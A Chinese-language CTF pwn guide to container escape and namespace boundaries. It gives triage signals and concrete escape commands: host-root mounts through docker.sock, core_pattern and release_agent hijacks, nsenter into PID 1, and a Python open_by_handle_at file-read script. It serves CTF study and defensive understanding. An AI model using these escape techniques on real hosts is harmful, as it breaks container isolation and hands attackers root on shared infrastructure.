---
title: "CTF Pwn - 容器逃逸与命名空间边界"
categories: ["pwn"]
topics:
  - "namespace/cgroup 隔离面"
  - "capability 与 seccomp"
  - "runc 与容器运行时缺陷"
  - "从容器到宿主的内核原语"
signals:
  - "题目给了 shell 且在容器内（/.dockerenv 或 /run/.containerenv）"
  - "提示逃逸到宿主读 /flag 或 /root"
  - "capsh --print 出现非默认 capability"
  - "/proc/1/root 或挂载点异常"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Pwn - 容器逃逸与命名空间边界

> **适用版本**：Linux 4.19–6.12（CTF 常见 5.4 / 5.15 / 6.1 自定义内核），Docker 20.10–26.x、runc 1.0–1.2、containerd 1.5–1.7、Kubernetes 1.24–1.31；cgroup v1/v2 与发行版默认 seccomp 档位差异需实测
> **最后更新**：2026-12-10
> **覆盖**：namespace/cgroup/chroot 隔离面、配置错误型逃逸、capability 与 seccomp、runc 运行时缺陷、内核原语型逃逸、容器内信息收集
> **参考**：Linux man-pages（namespaces/user_namespaces/capabilities）、内核 seccomp 文档、Docker 安全文档、runc 仓库、Kubernetes 安全文档

**与既有文章的分工**：本文只处理"从容器边界内走到宿主"的判定与选路；内核堆对象重叠的通用手法见 `pwn-kernel-heap-cross-cache.md`，`io_uring` 的注册资源与生命周期 UAF 见 `pwn-io-uring.md`，这里只在选原语时点名，不重复展开。

---

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

**信号一：容器指纹齐全**：`/.dockerenv` 或 `/run/.containerenv` 存在、`/proc/1/cgroup` 出现 `/docker/` 或 `/kubepods/`、主机名是 12 位十六进制短串，三条里任意两条命中即可判定"当前 shell 在容器里"。此时 flag 通常不在容器内，题目给的这个 root 只是容器内的 uid 0。先记录容器 ID，后面判断 `/proc/1/root` 时要用它做对照。

**信号二：题面点名"宿主"**：题面出现 escape / host / 宿主机 / 读宿主 `/flag` 或 `/root`，或 flag 路径写成 `/root/flag` 而容器内 `/root` 是空的。这类题的目标是跨命名空间访问路径，不是容器内提权，选路顺序固定为"配置错误优先、运行时其次、内核最后"。

**信号三：capability 超配**：`capsh --print` 的 Bounding set 里出现 `cap_sys_admin`、`cap_sys_ptrace`、`cap_dac_read_search`、`cap_net_admin`、`cap_sys_module` 中任意一个，说明运行时没有按默认集裁剪。默认 Docker 只给 14 个 cap 且不含上述五项，多出来的每一个都对应一条独立原语，先看差集再看具体能力。

**信号四：挂载与 `/proc/1/root` 异常**：`findmnt -R /` 的 SOURCE 列出现宿主绝对路径（`/var/lib/docker/...`、`/host`、`/rootfs`），或 `readlink /proc/1/ns/mnt` 与 `/proc/self/ns/mnt` 不一致。前者意味着宿主目录直接可见，后者意味着 1 号进程在另一个挂载命名空间里，`/proc/1/root` 可能就是宿主根。

**信号五：运行时与沙箱类型可疑**：`uname -r` 是自定义版本、`/proc/version` 带 gVisor/Kata/Firecracker 字样、`dmesg` 无输出、`/proc/kallsyms` 全是 0，说明不是普通 runc 容器。此时内核漏洞路线大概率不成立，要转向沙箱自身实现与兼容层的系统调用面。

Triage 决策（按序命中即停）：

1. 命中信号四且 `ls /proc/1/root/` 能列出宿主根：直接 `cat /proc/1/root/flag`，不做任何提权，先把分拿到。
2. `/var/run/docker.sock` 或 `/run/containerd/containerd.sock` 可写：用运行时 API 起一个挂宿主 `/` 的容器，两分钟内结束。
3. 有 `cap_sys_admin` 且 `/proc/sys` 可写或能挂 cgroup v1：走 `core_pattern` 或 `release_agent`。
4. 只有 `cap_dac_read_search`、`cap_sys_ptrace` 或宿主 bind mount：走 `open_by_handle_at` 与 `/proc/<pid>/root` 读文件。
5. 以上全不命中：题目给的是内核面，先读 `Seccomp` 与 `io_uring_disabled` 确认原语可用性，再按 `pwn-kernel-heap-cross-cache.md` 的路线打内核。

## 核心知识点

### 1. 隔离面：namespace、cgroup 与根文件系统

容器不是虚拟机，只是被裁剪过视图的普通进程。八类 namespace 各管一层：mnt 管挂载树、pid 管进程号与 `/proc` 可见性、net 管网卡路由端口、ipc 管 SysV 与 POSIX 消息队列、uts 管主机名与域名、user 管 uid/gid 映射与 capability 归属、cgroup 管可见的 cgroup 树、time 管时钟偏移；cgroup 负责资源限额但不隐藏对象，seccomp 过滤系统调用号与参数，LSM（AppArmor/SELinux）再过滤路径与操作。

决定"能不能逃"的是这些结构都挂在 task 的 `nsproxy`、`fs_struct`、`cred` 上：路径解析时内核用当前 mnt ns 找 dentry，`kill`/`ptrace` 时按 pid ns 翻译进程号，`mount` 时按 userns 判权。所以默认逃不出去不是靠"藏"，而是靠每一次访问都被重新检查；能打破它的只有内核缺陷，或运行时主动多给了权力。

chroot 不是安全边界：它只改 `fs_struct->root` 与 `pwd` 两个 dentry 指针，有 root 且未 drop `CAP_SYS_CHROOT` 时 `mkdir /tmp/j; chroot /tmp/j; cd ../../..` 就能回到原根。容器用的是 `pivot_root(2)` 把旧根挂到 `/.pivot_root` 再 umount，并配合 `mount --make-rprivate /` 防止挂载事件传回宿主。

```bash
ls -l /proc/self/ns                 # 每类 ns 一个链接，另有 *_for_children 别名
stat -c '%i %n' /proc/self/ns/*     # 记下 inode，后面和 /proc/1/ns 比
cat /proc/self/mountinfo | head -3  # 挂载树：看有没有宿主路径漏进来
cat /proc/self/cgroup               # v1 每子系统一行；v2 只有 0::/
findmnt -no FSTYPE,SOURCE /         # overlay 说明根是镜像层而非宿主块设备
```

失败分支：若 `/proc/1/ns/mnt` 与 `/proc/self/ns/mnt` 的 inode 相同，说明你和 1 号进程本来就共享挂载空间，`nsenter -t 1 -m` 不会带来任何变化，别在换 ns 上耗时间。

### 2. 配置错误：privileged、socket、bind mount 与两个全局写点

`--privileged` 同时给全部 capability、全部设备节点、关掉 seccomp 与 AppArmor，等于把内核接口直接交出去；挂 `/var/run/docker.sock` 等于把宿主 root 的 Docker API 交给容器；把宿主 `/` 或 `/var/lib/docker` bind mount 进来则是文件系统层面的直通。这三类不改任何内核配置就能用，剩下的两类靠 `CAP_SYS_ADMIN`：cgroup v1 的 `release_agent`，以及全局的 `core_pattern`。

`release_agent` 的原理是 cgroup v1 在每个层级留了"子组空了就执行"的回调：挂一个新的 v1 层级、把 `release_agent` 写成宿主视角的脚本路径、建子组并置 `notify_on_release=1`，让组内进程退出，宿主内核就以 root 在初始命名空间执行该脚本。cgroup v2 没有这个文件，这是 v2 环境下该手法失效的唯一原因。`core_pattern` 更直接：`/proc/sys/kernel/core_pattern` 是全局的、不随 namespace 复制，写成 `|/tmp/x` 后让任意进程 core，宿主 root 就会执行 `/tmp/x`；前提是 `/proc/sys` 可写，默认 Docker 挂成只读，只有 privileged 或显式放开才有。

```bash
mount | grep -E 'docker\.sock|/host|/rootfs|/var/lib/docker'
ls -l /var/run/docker.sock                    # 可写即等于宿主 root
fdisk -l 2>/dev/null | grep -E '^Disk /dev'   # privileged 才看得到宿主块设备
mount -t cgroup -o rdma cgroup /tmp/cg && ls /tmp/cg/release_agent
echo '|/tmp/pwn' > /proc/sys/kernel/core_pattern 2>/dev/null && echo core-pattern-writable
sh -c 'ulimit -c unlimited; kill -SEGV $$'    # 触发 core，宿主 root 执行 /tmp/pwn
```

失败分支：`mount -t cgroup` 返回 `no such device` 或 `EPERM` 说明内核只有 cgroup v2 或没给 `CAP_SYS_ADMIN`，接着试 `core_pattern` 是否可写；两条都不通就说明题目没给配置错误，转运行时或内核路线。

### 3. capability：三条能直接换到宿主文件的路线

`grep Cap /proc/self/status` 至少看四个字段：`CapEff`（当前生效）、`CapPrm`（permitted）、`CapBnd`（bounding，能 raise 的上限）、`CapAmb`（ambient，exec 后仍保留）；`NoNewPrivs=1` 会让 setuid 与文件 capability 全部失效。用 `capsh --decode=<CapEff 的十六进制>` 把位图翻成名字，再用 `cat /proc/sys/kernel/cap_last_cap` 确认位编号上限（5.9 之后是 40，以下发内核为准），否则高位会被静默漏读。

三条路线按直接程度排：`CAP_DAC_READ_SEARCH` 配合 `name_to_handle_at` + `open_by_handle_at`，文件句柄相对整个超级块解析，能绕过路径检查读到 bind mount 之外的同文件系统文件；`CAP_SYS_PTRACE` 能读 `/proc/<pid>/mem`、`process_vm_readv` 宿主进程，也能穿透 `ptrace_scope` 与 `dumpable=0`；`CAP_NET_ADMIN` 在 `--network=host` 下可做 ARP/DNS 欺骗与流量重定向，独立 netns 里通常只能横向移动，别高估。若 `CapBnd` 是全 1 位图，还能自己 `setcap cap_dac_read_search+ep /tmp/x` 把任意二进制提成带 cap 的程序。

```bash
grep -E 'Cap|Seccomp|NoNewPrivs' /proc/self/status
capsh --decode=00000000a80425fb      # 换成自己的 CapEff
cat /proc/sys/kernel/cap_last_cap    # 最高有效 capability 位号，防漏读
getcap -r / 2>/dev/null | head       # 镜像里已带 cap 的二进制
# CAP_DAC_READ_SEARCH：name_to_handle_at 取 handle → open_by_handle_at 绕路径
# CAP_SYS_PTRACE：/proc/<pid>/mem 与 process_vm_readv 直接读宿主进程
```

失败分支：decode 出来只有默认 14 位（没有 `cap_sys_admin`、`cap_dac_read_search`、`cap_sys_ptrace`）且 `CapBnd` 同样干净时，capability 路线全部封死，不要继续在 `open_by_handle_at` 上耗时间。

### 4. 运行时：runc 缺陷在 CTF 里通常被简化成"以 root 写某路径"

runc 是 OCI 运行时，容器进程由它 fork 出来，因此它天然持有宿主侧权限。历史上被反复利用的有三类：把自身可执行文件经 `/proc/self/exe` 暴露给容器，容器内改写后宿主下一次 `execve` 就以 root 执行被替换的二进制（CVE-2019-5736，影响 runc 1.0-rc 系列）；挂载与路径解析的 TOCTOU，例如符号链接交换（CVE-2021-30465）；把运行时打开的文件描述符泄漏进容器，`/proc/self/fd/N` 直接指到宿主目录（CVE-2024-21626）。cgroup 路径写入与挂载源的竞态属同一家族，具体编号需按内核与运行时版本核对。

CTF 不会让你完整复现这些链条，通常简化成：你已经是 root，且某条"运行时或宿主会执行/挂载"的路径对你可写（hook 脚本、`/proc/<pid>/exe`、`/run/containerd/` 下的配置）。此时要做的是确认这条路径，而不是堆 exploit。`nsenter` 系是另一条常见捷径：`nsenter -t <pid> -m -u -i -n -p` 一次进入目标的全部命名空间，前提是目标 pid 在当前 pid ns 可见（通常要 `--pid=host`），且对目标 user ns 持有 `CAP_SYS_ADMIN`。

```bash
runc --version 2>/dev/null | head -3          # 容器内多半没有，别当成否定证据
docker version --format '{{.Server.Version}}' 2>/dev/null
ls -l /proc/[0-9]*/exe 2>/dev/null | grep -Ei 'runc|containerd'
cat /proc/self/mountinfo | grep -Ei 'runc|overlay' | head -3
nsenter -t 1 -m -u -i -n -p -- cat /etc/hostname   # 目标 pid 必须可见
ls -l /proc/self/fd | head -10                # 有没有继承来的宿主 fd
```

失败分支：容器内查不到 runc 版本是常态（二进制在宿主），不能据此判定"没有运行时漏洞"；改看 `/proc/1/mountinfo` 的挂载源与 `/proc/self/fd` 是否指向宿主路径，能力比版本号更能决定路线。

### 5. 内核原语：seccomp 拦掉常用入口后怎么换路

`/proc/<pid>/root` 是性价比最高的一个：只要目标进程在当前 pid ns 可见且 ptrace 检查通过（同 uid、`dumpable=1`，或持有 `CAP_SYS_PTRACE`），`/proc/<pid>/root/flag` 就是那个进程根目录下的文件；共享 pid ns 时它直接就是宿主根，连漏洞都不用。`pidfd_open` 只要求 pid 可见，`pidfd_getfd` 则需要 `PTRACE_MODE_ATTACH` 权限，能从宿主进程复制出 fd（例如一条已连上 docker.sock 的连接），是比 `nsenter` 更细的原语。

被 seccomp 拦时的典型换路：`userfaultfd` 不可用（`vm.unprivileged_userfaultfd=0` 且无 `CAP_SYS_PTRACE`）就改用 FUSE、`SIGSTOP` 冻结线程、`mprotect` 制造 EFAULT 后重试来拉长竞态窗口；`io_uring_setup` 被拦就退回 `msg_msg`、`pipe_buffer` 这类通用对象（替代面见 `pwn-io-uring.md`）；`bpf` 与 `perf_event_open` 被拦就只能走纯数据面。前提是先分清 `EPERM` 来自 seccomp 还是 LSM。

为什么多数题最终落到"内核漏洞 + 改 cred"：配置干净时 namespace 检查由内核逐次执行，用户态没有任何 API 能改写 `nsproxy` 或 `cred`，剩下的唯一通用通道就是内核自身缺陷。但容器内改 `cred` 只得到"容器里的 root"——uid 是映射后的值，`nsproxy` 还指着原来的 ns。真正到宿主必须再走一步：改不随 namespace 复制的全局符号（`modprobe_path`、`core_pattern` 指向的 usermodehelper 入口），或直接改写宿主进程的 `cred`、`task_struct->nsproxy`，或把当前任务的 `fs_struct` 换成宿主根 dentry。

```bash
cat /proc/sys/vm/unprivileged_userfaultfd   # 0 = 非特权禁用 userfaultfd
cat /proc/sys/kernel/io_uring_disabled     # 2 = 彻底关闭
grep -E 'Seccomp|CapEff' /proc/self/status # EPERM 到底来自 seccomp 还是 LSM
cat /proc/1/root/etc/hostname; hostname    # 两者不同 → 1 号进程不在本 mnt ns
ls -l /proc/1/root                         # 指向宿主 / 时可直接 cp flag
```

失败分支：打开 `/proc/1/root/...` 返回 `EACCES` 而不是 `ENOENT`，说明路径存在但 ptrace 检查没过（uid 不同或 `dumpable=0`），应补 `CAP_SYS_PTRACE` 或先 `ptrace(PTRACE_ATTACH)` 再读，不要误判成"没有这个文件"。

### 6. 信息收集：一屏内要拿到的五个事实

第一，是不是容器：`/.dockerenv`、`/run/.containerenv`、`/proc/1/cgroup` 三处交叉验证；Podman 用 `/run/.containerenv`，Docker 用 `/.dockerenv`，两个都没有也不能排除（可能被删）。第二，什么运行时：`/proc/1/cgroup` 的 v1 路径里有 `/docker/<id>` 或 `/kubepods/...`，v2 只剩 `0::/`，此时改看 `/proc/1/mountinfo` 的 cgroup2 挂载源与 `/proc/1/comm`。

第三，命名空间共享情况：把 `/proc/self/ns/*` 与 `/proc/1/ns/*` 的 inode 逐一比对，相同即共享，其中 `pid` 与 `mnt` 两项最关键。第四，放权情况：`CapEff`/`CapBnd`/`CapAmb` 与 `Seccomp`/`Seccomp_filters`/`NoNewPrivs`。第五，宿主路径是否漏进来：`findmnt -R /` 看 SOURCE 列，bind mount 的 source 会原样写出宿主绝对路径，比 cgroup 文件可靠得多。

判 Docker 还是 K8s：`/var/run/secrets/kubernetes.io/serviceaccount` 存在、环境里有 `KUBERNETES_SERVICE_HOST` 或 `KUBERNETES_PORT`、`/proc/1/cgroup` 出现 `kubepods` 字样，三条任一命中即 K8s。K8s 题还要额外看 serviceaccount token 的权限，能用它直接调 API server 起 privileged Pod 时，整条链比打内核短得多。

```bash
cat /proc/1/cgroup; cat /proc/self/cgroup
findmnt -R / -o TARGET,SOURCE,FSTYPE | head -8
cat /proc/1/root/etc/hostname; hostname
ls /var/run/secrets/kubernetes.io/serviceaccount 2>/dev/null && echo K8S
env | grep -i kube
diff <(readlink /proc/1/ns/mnt) <(readlink /proc/self/ns/mnt) >/dev/null && echo same-mnt
```

失败分支：`/proc/1/root` 打不开时退到 `/proc/self/mountinfo` 的 source 列找宿主路径；若 source 全是 `overlay` 与 `tmpfs`，说明确实没有任何宿主路径泄漏，此时只能走运行时或内核路线。

## 攻击链与解题流程

### Step 1：一屏定型

**目的**：在动手前判定"配置错误直通"还是"内核面"，避免把 privileged 题当内核题打。

**命令**：`cat /proc/1/cgroup; findmnt -R / -o TARGET,SOURCE; grep Cap /proc/self/status; ls -l /var/run/docker.sock /dev | head`

**失败分支**：输出里没有任何宿主痕迹（source 全是 overlay 或 tmpfs、cap 是默认集、无 socket）时直接跳到 Step 4，不要在文件系统里盲目翻找。

### Step 2：把可选入口列成表

**目的**：按"能直接读到宿主文件"的代价排序，先试代价最低的一条。

**命令**：`capsh --print | head -20`、`getcap -r / 2>/dev/null`、`ls -l /dev | head -20`、`findmnt -R / -o TARGET,SOURCE`

**失败分支**：所有入口都需要"宿主侧触发"（如 runc 缺陷）时，先确认题目是否给了触发时机（重启、探针、定时任务），没有就先按内核路线准备。

### Step 3：配置错误直通

**目的**：用运行时或文件系统本身的能力，把容器 root 换成宿主 root。

**命令**：`docker -H unix:///var/run/docker.sock run --rm -v /:/host alpine chroot /host sh -c 'id; cat /flag'`

**失败分支**：socket 存在但报 `Permission denied`，多半是组权限（`ls -l` 看 0660 与属组），先用 `id` 对齐组；没有 docker CLI 就用 `curl --unix-socket` 直接打 HTTP API。

### Step 4：运行时与内核原语

**目的**：配置干净时，选择"写宿主会执行的路径"还是"打内核对象"。

**命令**：`grep Seccomp /proc/self/status`、`cat /proc/sys/kernel/io_uring_disabled`、`cat /proc/sys/vm/unprivileged_userfaultfd`、`ls -l /proc/1/root`

**失败分支**：`Seccomp_filters` 非 0 且常用原语全被拦时，先找允许的相邻系统调用（`openat2`、`clone3`、`splice`），仍不行就只保留纯内存破坏路线。

### Step 5：落地与回证

**目的**：证明读到的是宿主文件，而不是容器内同名的假 flag。

**命令**：`cat /proc/1/root/flag`、`stat -c '%d:%i %n' /flag /proc/1/root/flag`、`cat /proc/1/root/etc/hostname`

**失败分支**：两条路径的 `%d:%i` 相同说明是同一个文件（容器根就是宿主根），题目可能只是容器内权限不足而非逃逸题，回头重新判题。

## 常见变体与绕过

- **gVisor / Kata / Firecracker 沙箱**：`uname -r` 不像正常发行版、`dmesg` 无输出、`/proc/kallsyms` 全零时，不要打内核 CVE，改为研究兼容层与沙箱自身的系统调用实现，版本可从 `/proc/version` 与启动参数推。
- **rootless Docker / Podman + userns**：容器内 uid 0 映射到宿主普通用户，改 `cred` 只在 userns 内生效，必须叠加 userns→init ns 的提升（overlayfs copy_up 与文件 capability 是常见组合，具体编号按版本核对）。
- **K8s 的 RuntimeDefault seccomp**：默认档会拦 `io_uring_setup`、`userfaultfd`、`bpf`，先 `grep Seccomp_filters /proc/self/status` 再决定原语，别写完 exploit 才发现系统调用直接 `EPERM`。
- **cgroup v2 环境**：`release_agent` 不存在，但 `cgroup.procs` 与 `cgroup.kill` 仍可写，配合 `core_pattern` 或 usermodehelper 才是替代路线。
- **只给 socket 不给 CLI**：`curl --unix-socket` 走 HTTP API，或 `socat UNIX-CONNECT:/var/run/docker.sock TCP-LISTEN:2375` 转发到本地再用熟悉的客户端。
- **共享 pid ns 但 mnt 隔离**：`/proc/<pid>/root` 可读宿主根（只读也够拿 flag），写入则要 `CAP_SYS_ADMIN` 或换挂载源。

## 工具与脚本模板

盘点脚本，全部只读，输出直接对应六个判据：

    #!/bin/sh
    id; hostname; uname -r
    cat /.dockerenv >/dev/null 2>&1 && echo dockerenv
    cat /run/.containerenv >/dev/null 2>&1 && echo containerenv
    grep -E 'CapEff|CapBnd|CapAmb|Seccomp|NoNewPrivs' /proc/self/status
    cat /proc/1/cgroup
    findmnt -R / -o TARGET,SOURCE,FSTYPE | head -8
    ls -l /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
    cat /proc/1/root/etc/hostname 2>/dev/null; hostname

`id` 决定本地提权空间，`CapBnd` 决定还能不能 raise，`findmnt` 的 SOURCE 列是宿主路径的唯一可靠来源，最后一行两个 hostname 不同才说明 1 号进程在别的 mnt ns。

`CAP_DAC_READ_SEARCH` 的 `open_by_handle_at` 探测，注意 `handle_bytes` 必须先填容量再调用：

    # 只对 exportfs 可用的底层 fs（ext4/xfs）有效，overlay 根多返回 ESTALE
    import ctypes, os
    class FH(ctypes.Structure):
        _fields_ = [("handle_bytes", ctypes.c_uint), ("handle_type", ctypes.c_int),
                    ("f_handle", ctypes.c_ubyte * 128)]
    libc = ctypes.CDLL("libc.so.6", use_errno=True)
    fh, mid = FH(), ctypes.c_int(); fh.handle_bytes = 128
    mfd = os.open("/", os.O_RDONLY)          # 挂载点 fd 决定解析到哪个超级块
    libc.name_to_handle_at(mfd, b"/etc/hostname", ctypes.byref(fh), ctypes.byref(mid), 0)
    hfd = libc.open_by_handle_at(mfd, ctypes.byref(fh), os.O_RDONLY)
    print(os.read(hfd, 64))                  # errno=EPERM 说明 cap 没真正生效

`mid` 是 mount id，可和 `/proc/self/mountinfo` 第一条对照；返回 `ESTALE` 说明句柄跨了 overlay 层，换 bind mount 的挂载点当 `mfd` 再试。

两条最短逃逸，参数含义写在注释里：

    # 有 docker.sock：起一个把宿主根挂到 /host 的容器
    docker -H unix:///var/run/docker.sock run --rm -v /:/host alpine chroot /host cat /flag
    # 无 CLI：直接读 Docker HTTP API 的版本，确认可用后再 create/start
    curl --unix-socket /var/run/docker.sock -s http://localhost/version
    # 共享 pid ns 且对目标 userns 有 CAP_SYS_ADMIN：进目标全部命名空间
    nsenter -t 1 -m -u -i -n -p -- sh -c 'id; cat /flag'

`-t` 是目标 pid（必须是宿主 init 或宿主侧进程），`-m -u -i -n -p` 依次是 mnt/uts/ipc/net/pid，不加 `-U` 是为了保持在目标 user ns 里的既有权限。

## 易错点与验证

| 易错点 | 现象 | 纠正 |
|---|---|---|
| 把容器内 uid 0 当成逃逸成功 | `getuid()==0` 但 `ls /proc/1/root` 还是容器根 | 容器 root 只是 userns 内的映射，继续找宿主路径或全局写点 |
| 认为 privileged 必然能逃 | 挂载宿主分区报 `No such device` | 先 `fdisk -l` 确认能看到块设备，再按分区号 `mount /dev/sda1 /mnt` |
| 在 cgroup v2 上照抄 `release_agent` | `/sys/fs/cgroup` 下没有该文件 | v2 无此接口，改走 `core_pattern` 或 usermodehelper |
| 把 seccomp 拦截当成权限不足 | 系统调用返回 `EPERM` 而非 `EACCES` | 看 `Seccomp` 与 `Seccomp_filters`，EPERM 多来自 seccomp/LSM |
| `nsenter` 直接失败就放弃 | `Operation not permitted` | 先确认 pid ns 是否共享、目标 pid 是否可见，缺 `CAP_SYS_ADMIN` 只能走内核 |
| 把 `/proc/1/root` 当宿主根 | 读到的其实是容器自己的根 | 用 hostname 与 inode 比对确认，只有 1 号进程在宿主 mnt ns 时才成立 |

验证里程碑：能说清"我在哪个 ns" → 能列出一条宿主路径 → 能读到宿主文件且 hostname 与容器不同 → 改 `cred` 或换 ns 后 `/proc/1/root` 指向宿主 → flag 内容与题面一致。任一步对不上就退回上一步，不要连试三种利用。

## 进阶方向

- 读 `kernel/nsproxy.c` 的 `copy_namespaces` 与 `fs/namespace.c` 的 `pivot_root`：弄清哪些结构 fork 时被复制、哪些是全局单例，直接决定"改 cred 之后还差哪一步"。
- 读 `kernel/umh.c` 的 `call_usermodehelper`：`modprobe_path`、`core_pattern` 这类全局入口为什么能穿透 namespace，是 CTF 里最稳的第二跳。
- 对比 `pidfd_open`、`pidfd_getfd`、`process_madvise` 的权限检查差异，这些新系统调用在跨 ns 场景下的 `PTRACE_MODE_ATTACH` 判断常被出题人改松。
- userns 与 overlayfs 的组合仍是 rootless 环境主线，按内核版本核对 copy_up 与 `security.capability` xattr 的处理路径。
- Kubernetes 侧读官方安全文档的 Pod Security Standards 与 `securityContext` 字段，判断题目 manifest 里哪些写法等价于 `privileged`。

## 参考来源

1. `namespaces(7)` 与 `user_namespaces(7)` - Linux manual pages — https://man7.org/linux/man-pages/man7/namespaces.7.html 、https://man7.org/linux/man-pages/man7/user_namespaces.7.html — 访问于 2026-12-10
2. `capabilities(7)` - Linux manual page — https://man7.org/linux/man-pages/man7/capabilities.7.html — 访问于 2026-12-10
3. Seccomp filter - Linux kernel documentation — https://docs.kernel.org/userspace-api/seccomp_filter.html — 访问于 2026-12-10
4. Docker Engine security — https://docs.docker.com/engine/security/ — 访问于 2026-12-10
5. runc - Open Container Initiative runtime — https://github.com/opencontainers/runc — 访问于 2026-12-10
6. Kubernetes Security - Concepts — https://kubernetes.io/docs/concepts/security/ — 访问于 2026-12-10
